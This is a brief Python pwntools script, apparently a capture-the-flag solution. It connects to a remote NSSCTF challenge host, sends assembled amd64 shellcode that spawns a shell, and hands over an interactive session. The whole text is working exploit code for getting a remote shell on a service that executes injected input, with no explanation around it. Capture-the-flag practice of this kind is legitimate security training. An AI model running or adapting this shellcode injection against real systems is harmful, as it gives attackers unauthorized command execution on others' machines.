from pwn import *

context(arch = 'amd64', os = 'linux', log_level = 'debug')

p = remote('node5.anna.nssctf.cn', '23548')

shellcode = asm(shellcraft.sh())

p.send(shellcode)
p.interactive()